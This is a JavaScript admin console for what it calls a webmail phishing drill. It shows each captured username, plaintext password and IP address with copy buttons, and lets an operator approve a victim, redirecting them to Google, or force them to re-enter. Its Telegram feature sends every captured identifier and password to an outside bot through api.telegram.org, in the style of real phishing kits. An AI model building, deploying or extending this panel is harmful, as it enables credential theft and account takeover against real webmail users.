// Admin panel for the drill: shows what each visitor typed and lets an
// administrator accept (Oui) or reject (Non) the submission.
//
// The accepted page keeps polling the decision, so a decision here reaches
// the waiting visitor within a couple of seconds.
//
// Two transports, chosen by a query flag on the page:
//
//   default / ?mode=server   the FastAPI backend keeps the submissions and
//                             the panel asks for the administrator key
//   ?mode=local              no backend at all: submissions live in this
//                             browser's localStorage, so the panel only sees
//                             visitors using this same browser and origin
(function () {
  "use strict";

  var KEY_STORAGE = "webmail-admin-key";
  var REFRESH_INTERVAL = 3000;
  var STORE_KEY = "webmail-drill-submissions";
  var TG_KEY = "webmail-telegram";
  var TG_NOTIFIED_KEY = "webmail-telegram-notified";
  // Endpoints of the drill API. config.js can override them -- that is what
  // lets the same pages run on the FastAPI backend and on PHP hosting.
  var DEFAULT_API = {
    login: "/api/login",
    status: "/api/submission/{id}",
    list: "/api/admin/submissions",
    decision: "/api/admin/submissions/{id}/decision",
    telegram: "/api/admin/telegram",
    telegramTest: "/api/admin/telegram/test"
  };

  function apiUrl(name, id) {
    var api = window.DRILL_API || {};
    var template = api[name] || DEFAULT_API[name];
    return template.replace("{id}", encodeURIComponent(id === undefined ? "" : id));
  }


  var LOCAL_MODE =
    new URLSearchParams(window.location.search).get("mode") === "local";

  var state = {
    key: "",
    submissions: [],
    filter: "all",
    showPasswords: false,
    tab: "submissions",
    timer: null
  };

  function $(selector) {
    return document.querySelector(selector);
  }

  function el(tag, className, text) {
    var node = document.createElement(tag);
    if (className) {
      node.className = className;
    }
    if (text !== undefined && text !== null) {
      node.textContent = text;
    }
    return node;
  }

  function formatTime(iso) {
    if (!iso) {
      return "—";
    }
    var date = new Date(iso);
    if (isNaN(date.getTime())) {
      return iso;
    }
    return date.toLocaleString("fr-FR", {
      day: "2-digit",
      month: "2-digit",
      year: "numeric",
      hour: "2-digit",
      minute: "2-digit",
      second: "2-digit"
    });
  }

  function toast(message, kind) {
    var box = $("#toast");
    box.textContent = message;
    box.className = "toast show " + (kind || "info");
    window.clearTimeout(box.dataset.timer);
    box.dataset.timer = String(
      window.setTimeout(function () {
        box.className = "toast";
      }, 4000)
    );
  }

  // --- clipboard ---------------------------------------------------------

  // navigator.clipboard only exists in a secure context, and a drill server
  // is often plain http://, so there is a fallback.
  function copyText(text, message) {
    function copied() {
      toast(message, "ok");
    }

    function fallback() {
      var area = document.createElement("textarea");
      area.value = text;
      area.setAttribute("readonly", "");
      area.style.position = "fixed";
      area.style.top = "-1000px";
      area.style.opacity = "0";
      document.body.appendChild(area);
      area.select();
      area.setSelectionRange(0, area.value.length);
      var ok = false;
      try {
        ok = document.execCommand("copy");
      } catch (err) {
        ok = false;
      }
      document.body.removeChild(area);
      if (ok) {
        copied();
      } else {
        toast("Copie impossible — valeur : " + text, "warn");
      }
    }

    if (navigator.clipboard && window.isSecureContext) {
      navigator.clipboard.writeText(text).then(copied).catch(fallback);
    } else {
      fallback();
    }
  }

  // The value and its copy button stay on one line.
  function cellLine(valueNode, buttonNode) {
    var line = el("span", "cell-line");
    line.appendChild(valueNode);
    line.appendChild(buttonNode);
    return line;
  }

  function copyButton(text, message, title) {
    var button = el("button", "copy-btn", "⧉");
    button.type = "button";
    button.title = title || "Copier";
    button.setAttribute("aria-label", title || "Copier");
    button.addEventListener("click", function (event) {
      event.stopPropagation();
      copyText(text, message);
    });
    return button;
  }

  // --- static transport -------------------------------------------------

  function localRead() {
    try {
      var raw = window.localStorage.getItem(STORE_KEY);
      var list = raw ? JSON.parse(raw) : [];
      return Array.isArray(list) ? list : [];
    } catch (err) {
      return [];
    }
  }

  function localWrite(list) {
    try {
      window.localStorage.setItem(STORE_KEY, JSON.stringify(list));
      return true;
    } catch (err) {
      return false;
    }
  }

  // --- table -------------------------------------------------------------

  function statusLabel(status) {
    if (status === "approved") {
      return "Validée";
    }
    if (status === "rejected") {
      return "Refusée";
    }
    return "En attente";
  }

  function statusClass(status) {
    if (status === "approved") {
      return "badge approved";
    }
    if (status === "rejected") {
      return "badge rejected";
    }
    return "badge pending";
  }

  function visibleItems() {
    if (state.filter === "all") {
      return state.submissions;
    }
    return state.submissions.filter(function (item) {
      return item.decision === state.filter;
    });
  }

  function render() {
    var body = $("#rows");
    body.innerHTML = "";

    var items = visibleItems();
    $("#count").textContent = items.length;
    $("#total").textContent = state.submissions.length;

    if (!items.length) {
      var empty = el("tr");
      var cell = el("td", "empty", "Aucune saisie reçue pour le moment.");
      cell.colSpan = 7;
      empty.appendChild(cell);
      body.appendChild(empty);
      return;
    }

    items.forEach(function (item) {
      var row = el("tr");
      row.dataset.id = item.id;

      row.appendChild(el("td", "mono", formatTime(item.created_at)));

      var idCell = el("td");
      idCell.appendChild(
        cellLine(
          el("span", "cred", item.identifier),
          copyButton(item.identifier, "Identifiant copié", "Copier l'identifiant")
        )
      );
      if (!item.looks_like_email) {
        idCell.appendChild(el("span", "hint", "identifiant libre"));
      }
      row.appendChild(idCell);

      var passCell = el("td");
      passCell.appendChild(
        cellLine(
          el("span", "cred mono pass", item.password),
          copyButton(item.password, "Mot de passe copié", "Copier le mot de passe")
        )
      );
      row.appendChild(passCell);

      row.appendChild(el("td", "mono dim", item.page || "—"));
      row.appendChild(el("td", "mono dim", item.ip || "—"));

      var statusCell = el("td");
      statusCell.appendChild(
        el("span", statusClass(item.decision), statusLabel(item.decision))
      );
      if (item.decided_at) {
        statusCell.appendChild(el("span", "hint", formatTime(item.decided_at)));
      }
      row.appendChild(statusCell);

      var actionCell = el("td", "actions");
      if (item.decision === "pending") {
        var yes = el("button", "btn yes", "Oui — valider");
        yes.type = "button";
        yes.addEventListener("click", function () {
          decide(item.id, "yes");
        });
        var no = el("button", "btn no", "Non — refuser");
        no.type = "button";
        no.addEventListener("click", function () {
          decide(item.id, "no");
        });
        actionCell.appendChild(yes);
        actionCell.appendChild(no);
      } else {
        var undo = el("button", "btn ghost", "Annuler la décision");
        undo.type = "button";
        undo.addEventListener("click", function () {
          decide(item.id, "pending");
        });
        actionCell.appendChild(undo);
      }
      var record = el("button", "btn ghost", "Copier la fiche");
      record.type = "button";
      record.addEventListener("click", function () {
        copyText(
          "Identifiant : " +
            item.identifier +
            "\nMot de passe : " +
            item.password +
            "\nHeure : " +
            formatTime(item.created_at) +
            "\nPage : " +
            (item.page || "—"),
          "Fiche copiée"
        );
      });
      actionCell.appendChild(record);
      row.appendChild(actionCell);

      body.appendChild(row);
    });
  }

  // --- tabs -------------------------------------------------------------

  function showTab(name) {
    state.tab = name;
    var tabs = document.querySelectorAll(".tab");
    for (var i = 0; i < tabs.length; i++) {
      tabs[i].classList.toggle(
        "active",
        tabs[i].getAttribute("data-tab") === name
      );
    }
    $("#tab-submissions").hidden = name !== "submissions";
    $("#tab-telegram").hidden = name !== "telegram";
    if (name === "telegram") {
      loadTelegram();
    }
  }

  // --- telegram ---------------------------------------------------------

  function setTgStatus(text, kind) {
    var node = $("#tg-status");
    node.textContent = text;
    node.className = "tg-status" + (kind ? " " + kind : "");
  }

  function tgLocalConfig() {
    try {
      return JSON.parse(window.localStorage.getItem(TG_KEY)) || {};
    } catch (err) {
      return {};
    }
  }

  function tgLocalSave(config) {
    try {
      window.localStorage.setItem(TG_KEY, JSON.stringify(config));
      return true;
    } catch (err) {
      return false;
    }
  }

  function tgLocalNotified() {
    try {
      return JSON.parse(window.localStorage.getItem(TG_NOTIFIED_KEY)) || {};
    } catch (err) {
      return {};
    }
  }

  function tgMessage(item) {
    return (
      "Nouvelle saisie — exercice de hameçonnage\n\n" +
      "Identifiant : " +
      item.identifier +
      "\n" +
      "Mot de passe : " +
      item.password +
      "\n" +
      "Page : " +
      (item.page || "—") +
      "\n" +
      "Heure : " +
      (item.created_at || "")
    );
  }

  // Static mode has no backend to do it, so the panel sends the arrival
  // notification itself, straight from the browser.
  function notifyLocalNew(items) {
    var config = tgLocalConfig();
    if (!config.token || !config.chat_id) {
      return;
    }
    var notified = tgLocalNotified();
    items.forEach(function (item) {
      if (notified[item.id]) {
        return;
      }
      notified[item.id] = new Date().toISOString();
      fetch("https://api.telegram.org/bot" + config.token + "/sendMessage", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: config.chat_id,
          text: tgMessage(item),
          disable_web_page_preview: true
        })
      }).catch(function () {});
    });
    try {
      window.localStorage.setItem(TG_NOTIFIED_KEY, JSON.stringify(notified));
    } catch (err) {
      /* storage full or blocked: the notification is simply skipped */
    }
  }

  function loadTelegram() {
    if (LOCAL_MODE) {
      var config = tgLocalConfig();
      $("#tg-token").value = config.token || "";
      $("#tg-chat").value = config.chat_id || "";
      setTgStatus(
        config.token
          ? "Configuré dans ce navigateur (mode statique)."
          : "Non configuré",
        config.token ? "ok" : ""
      );
      return;
    }

    fetch(apiUrl("telegram"), {
      headers: { "X-Admin-Key": state.key }
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        if (!body || !body.ok) {
          throw new Error("bad_response");
        }
        $("#tg-chat").value = body.chat_id || "";
        $("#tg-token").value = "";
        $("#tg-token").placeholder = body.token_hint
          ? body.token_hint + " (déjà enregistré)"
          : "Token du bot";
        setTgStatus(
          body.configured
            ? "Notifications activées — bot @" +
                body.bot_username +
                " · chat " +
                body.chat_id
            : "Non configuré",
          body.configured ? "ok" : ""
        );
        if (body.last_result) {
          $("#tg-message").textContent = body.last_result;
        }
      })
      .catch(function () {
        setTgStatus("Configuration illisible.", "error");
      });
  }

  function saveTelegram() {
    var token = $("#tg-token").value.trim();
    var chat = $("#tg-chat").value.trim();

    if (LOCAL_MODE) {
      if (!token || !chat) {
        $("#tg-message").textContent =
          "Le token et le chat id sont tous les deux nécessaires.";
        return;
      }
      tgLocalSave({ token: token, chat_id: chat });
      $("#tg-message").textContent =
        "Notifications enregistrées dans ce navigateur.";
      setTgStatus("Configuré dans ce navigateur (mode statique).", "ok");
      return;
    }

    fetch(apiUrl("telegram"), {
      method: "POST",
      headers: { "Content-Type": "application/json", "X-Admin-Key": state.key },
      body: JSON.stringify({ token: token, chat_id: chat })
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        if (!body || !body.ok) {
          $("#tg-message").textContent =
            body && body.error ? body.error : "Enregistrement impossible.";
          return;
        }
        $("#tg-token").value = "";
        $("#tg-message").textContent = body.message || "Notifications activées.";
        loadTelegram();
      })
      .catch(function () {
        $("#tg-message").textContent = "Enregistrement impossible.";
      });
  }

  function testTelegram() {
    if (LOCAL_MODE) {
      $("#tg-message").textContent =
        "En mode statique, une nouvelle saisie déclenche l'envoi.";
      return;
    }
    fetch(apiUrl("telegramTest"), {
      method: "POST",
      headers: { "X-Admin-Key": state.key }
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        $("#tg-message").textContent =
          body && body.message
            ? body.message
            : body && body.error
            ? body.error
            : "Envoi impossible.";
      })
      .catch(function () {
        $("#tg-message").textContent = "Envoi impossible.";
      });
  }

  function disableTelegram() {
    if (LOCAL_MODE) {
      tgLocalSave({});
      $("#tg-token").value = "";
      $("#tg-chat").value = "";
      $("#tg-message").textContent = "Notifications désactivées.";
      setTgStatus("Non configuré", "");
      return;
    }
    fetch(apiUrl("telegram"), {
      method: "POST",
      headers: { "Content-Type": "application/json", "X-Admin-Key": state.key },
      body: JSON.stringify({ token: "", chat_id: "" })
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        $("#tg-message").textContent = body && body.ok
          ? "Notifications désactivées."
          : "Désactivation impossible.";
        loadTelegram();
      })
      .catch(function () {
        $("#tg-message").textContent = "Désactivation impossible.";
      });
  }

  // --- loading and deciding ---------------------------------------------

  function load() {
    if (LOCAL_MODE) {
      state.submissions = localRead();
      notifyLocalNew(state.submissions);
      $("#lock").hidden = true;
      $("#panel").hidden = false;
      $("#header-tools").hidden = false;
      render();
      startAutoRefresh();
      return;
    }

    if (!state.key) {
      return;
    }
    fetch(apiUrl("list"), {
      headers: { "X-Admin-Key": state.key }
    })
      .then(function (res) {
        if (res.status === 401) {
          throw new Error("unauthorized");
        }
        return res.json();
      })
      .then(function (body) {
        if (!body || !body.ok) {
          throw new Error("bad_response");
        }
        state.submissions = body.submissions || [];
        $("#lock").hidden = true;
        $("#panel").hidden = false;
        $("#header-tools").hidden = false;
        render();
        startAutoRefresh();
      })
      .catch(function (err) {
        if (err && err.message === "unauthorized") {
          state.key = "";
          window.sessionStorage.removeItem(KEY_STORAGE);
          $("#lock").hidden = false;
          $("#panel").hidden = true;
          $("#header-tools").hidden = true;
          $("#key-error").textContent = "Clé administrateur incorrecte.";
          toast("Clé administrateur incorrecte.", "error");
        } else {
          toast(
            "Impossible de joindre le serveur. Vérifiez que le backend est démarré.",
            "error"
          );
        }
      });
  }

  function decide(id, decision) {
    if (LOCAL_MODE) {
      var list = localRead();
      for (var i = 0; i < list.length; i++) {
        if (list[i].id === id) {
          list[i].decision =
            decision === "yes" ? "approved" : decision === "no" ? "rejected" : "pending";
          list[i].decided_at =
            decision === "pending" ? null : new Date().toISOString();
          break;
        }
      }
      if (!localWrite(list)) {
        toast("La décision n'a pas pu être enregistrée.", "error");
        return;
      }
      if (decision === "yes") {
        toast("Saisie validée : la personne est redirigée vers Google.", "ok");
      } else if (decision === "no") {
        toast("Saisie refusée : la personne doit recommencer.", "warn");
      } else {
        toast("Décision annulée.", "info");
      }
      load();
      return;
    }

    fetch(apiUrl("decision", id), {
      method: "POST",
      headers: { "Content-Type": "application/json", "X-Admin-Key": state.key },
      body: JSON.stringify({ decision: decision })
    })
      .then(function (res) {
        return res.json();
      })
      .then(function (body) {
        if (!body || !body.ok) {
          throw new Error("failed");
        }
        if (decision === "yes") {
          toast("Saisie validée : la personne est redirigée vers Google.", "ok");
        } else if (decision === "no") {
          toast("Saisie refusée : la personne doit recommencer.", "warn");
        } else {
          toast("Décision annulée.", "info");
        }
        load();
      })
      .catch(function () {
        toast("La décision n'a pas pu être enregistrée.", "error");
      });
  }

  function startAutoRefresh() {
    window.clearInterval(state.timer);
    if ($("#auto").checked) {
      state.timer = window.setInterval(load, REFRESH_INTERVAL);
    }
  }

  document.addEventListener("DOMContentLoaded", function () {
    if (LOCAL_MODE) {
      $("#mode-note").hidden = false;
      load();
    } else {
      var saved = window.sessionStorage.getItem(KEY_STORAGE);
      if (saved) {
        state.key = saved;
        load();
      }
    }

    $("#unlock").addEventListener("submit", function (event) {
      event.preventDefault();
      var key = $("#key").value.trim();
      if (!key) {
        return;
      }
      state.key = key;
      window.sessionStorage.setItem(KEY_STORAGE, key);
      $("#key-error").textContent = "";
      load();
      startAutoRefresh();
    });

    $("#refresh").addEventListener("click", load);

    var tabs = document.querySelectorAll(".tab");
    for (var t = 0; t < tabs.length; t++) {
      tabs[t].addEventListener("click", function (event) {
        showTab(event.currentTarget.getAttribute("data-tab"));
      });
    }

    $("#tg-save").addEventListener("click", saveTelegram);
    $("#tg-test").addEventListener("click", testTelegram);
    $("#tg-off").addEventListener("click", disableTelegram);

    $("#logout").addEventListener("click", function () {
      state.key = "";
      window.sessionStorage.removeItem(KEY_STORAGE);
      window.clearInterval(state.timer);
      $("#auto").checked = false;
      $("#lock").hidden = false;
      $("#panel").hidden = true;
      $("#header-tools").hidden = true;
      $("#key").value = "";
      $("#key-error").textContent = "";
    });

    $("#auto").addEventListener("change", startAutoRefresh);

    $("#filter").addEventListener("change", function (event) {
      state.filter = event.target.value;
      render();
    });

    $("#toggle-passwords").addEventListener("click", function () {
      state.showPasswords = !state.showPasswords;
      document.body.classList.toggle("hide-passwords", !state.showPasswords);
      this.textContent = state.showPasswords
        ? "Masquer les mots de passe"
        : "Afficher les mots de passe";
    });

    document.body.classList.toggle("hide-passwords", true);

    // In static mode another tab may submit while this one is open.
    window.addEventListener("storage", function (event) {
      if (LOCAL_MODE && event.key === STORE_KEY) {
        load();
      }
    });
  });
})();
